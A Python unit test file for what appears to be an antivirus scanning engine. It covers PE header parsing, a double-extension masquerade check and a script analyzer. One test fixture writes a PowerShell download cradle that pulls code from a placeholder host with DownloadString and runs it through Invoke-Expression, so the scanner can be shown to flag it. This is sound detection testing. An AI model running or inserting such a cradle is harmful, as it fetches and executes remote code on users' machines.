"""Unit tests for PE static parser, script analyzer, and contextual heuristics."""

from __future__ import annotations

import struct
from pathlib import Path

from sentinel.engine.api import SentinelEngine
from sentinel.engine.detection.base import FileContext
from sentinel.engine.detection.script_analyzer import ScriptStaticAnalyzer
from sentinel.engine.detection.static_analyzer import PEStaticAnalyzer, parse_pe_bytes
from sentinel.engine.models import EvidenceStrength, FileOutcome, Verdict
from sentinel.engine.scanning.cache import ScanCache


def _build_minimal_pe(*, signed: bool = False, payload: bytes = b"") -> bytes:
    buf = bytearray(512 + len(payload))
    buf[0:2] = b"MZ"
    pe_offset = 0x80
    struct.pack_into("<I", buf, 60, pe_offset)
    buf[pe_offset : pe_offset + 4] = b"PE\x00\x00"
    # COFF: Machine=x86(0x14c), Sections=1, OptSize=224
    struct.pack_into("<HHIIIHH", buf, pe_offset + 4, 0x014C, 1, 0, 0, 0, 224, 0x0102)
    opt_off = pe_offset + 24
    struct.pack_into("<H", buf, opt_off, 0x010B)  # PE32 magic
    if signed:
        struct.pack_into("<II", buf, opt_off + 128, 0x4000, 0x200)
    sec_off = opt_off + 224
    buf[sec_off : sec_off + 5] = b".text"
    struct.pack_into("<II", buf, sec_off + 16, max(16, len(payload)), 512)
    if payload:
        buf[512 : 512 + len(payload)] = payload
    return bytes(buf)


def test_pe_parser_valid_unsigned_vs_signed(tmp_path: Path):
    unsigned_pe = tmp_path / "unsigned_app.exe"
    unsigned_pe.write_bytes(_build_minimal_pe(signed=False, payload=b"hello world app"))

    signed_pe = tmp_path / "signed_app.exe"
    signed_pe.write_bytes(_build_minimal_pe(signed=True, payload=b"hello world app"))

    assert parse_pe_bytes(unsigned_pe.read_bytes()).has_security_directory is False
    assert parse_pe_bytes(signed_pe.read_bytes()).has_security_directory is True

    engine = SentinelEngine.default(
        definitions_db_path=tmp_path / "defs.db",
        cache=ScanCache(tmp_path / "cache.db"),
    )
    res_unsigned = engine.scan_file(unsigned_pe)
    res_signed = engine.scan_file(signed_pe)

    # Unsigned legitimate PE must NOT be classified as malicious!
    assert res_unsigned.status == FileOutcome.CLEAN
    assert res_signed.status == FileOutcome.CLEAN


def test_pe_parser_handles_malformed_and_truncated_gracefully(tmp_path: Path):
    truncated = tmp_path / "broken.exe"
    truncated.write_bytes(b"MZ" + b"\x00" * 10)
    info = parse_pe_bytes(truncated.read_bytes())
    assert info.valid is False
    assert info.malformed_reason is not None

    analyzer = PEStaticAnalyzer()
    ctx = FileContext(
        path=truncated,
        file_type="mz_binary",
        size_bytes=12,
        header=truncated.read_bytes(),
    )
    ev = analyzer.inspect(ctx)
    assert len(ev) == 1
    assert ev[0].strength == EvidenceStrength.WEAK_CONTEXT

    # Unsupported non-PE file returns empty list cleanly
    txt = tmp_path / "readme.txt"
    txt.write_text("Just plain documentation")
    assert analyzer.inspect(FileContext(path=txt, file_type="text", size_bytes=24, header=b"Just")) == []


def test_double_extension_masquerade_pe_is_suspicious_not_malicious(tmp_path: Path):
    fake_doc = tmp_path / "invoice.pdf.exe"
    fake_doc.write_bytes(_build_minimal_pe(signed=False, payload=b"dummy"))

    engine = SentinelEngine.default(
        definitions_db_path=tmp_path / "defs.db",
        cache=ScanCache(tmp_path / "cache.db"),
    )
    res = engine.scan_file(fake_doc)
    assert res.status == FileOutcome.SUSPICIOUS
    assert res.verdict == Verdict.SUSPICIOUS


def test_script_analyzer_ordinary_vs_obfuscated_cradle(tmp_path: Path):
    clean_ps1 = tmp_path / "backup.ps1"
    clean_ps1.write_text("Write-Output 'Starting nightly backup'\nGet-Date\n")

    obf_ps1 = tmp_path / "dropper.ps1"
    obf_ps1.write_text(
        "powershell -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAHQAZQBzAHQAIgA=\n"
        "$c = New-Object System.Net.WebClient; Invoke-Expression ($c.DownloadString('https://example.invalid/a'))\n"
    )

    analyzer = ScriptStaticAnalyzer()
    assert (
        analyzer.inspect(
            FileContext(path=clean_ps1, file_type="script", size_bytes=clean_ps1.stat().st_size)
        )
        == []
    )
    ev = analyzer.inspect(
        FileContext(path=obf_ps1, file_type="script", size_bytes=obf_ps1.stat().st_size)
    )
    assert len(ev) == 1
    assert ev[0].strength == EvidenceStrength.MODERATE

    engine = SentinelEngine.default(
        definitions_db_path=tmp_path / "defs.db",
        cache=ScanCache(tmp_path / "cache.db"),
    )
    assert engine.scan_file(clean_ps1).status == FileOutcome.CLEAN
    assert engine.scan_file(obf_ps1, yara_enabled=False).status == FileOutcome.SUSPICIOUS
    assert engine.scan_file(obf_ps1).status in (FileOutcome.SUSPICIOUS, FileOutcome.MALICIOUS)
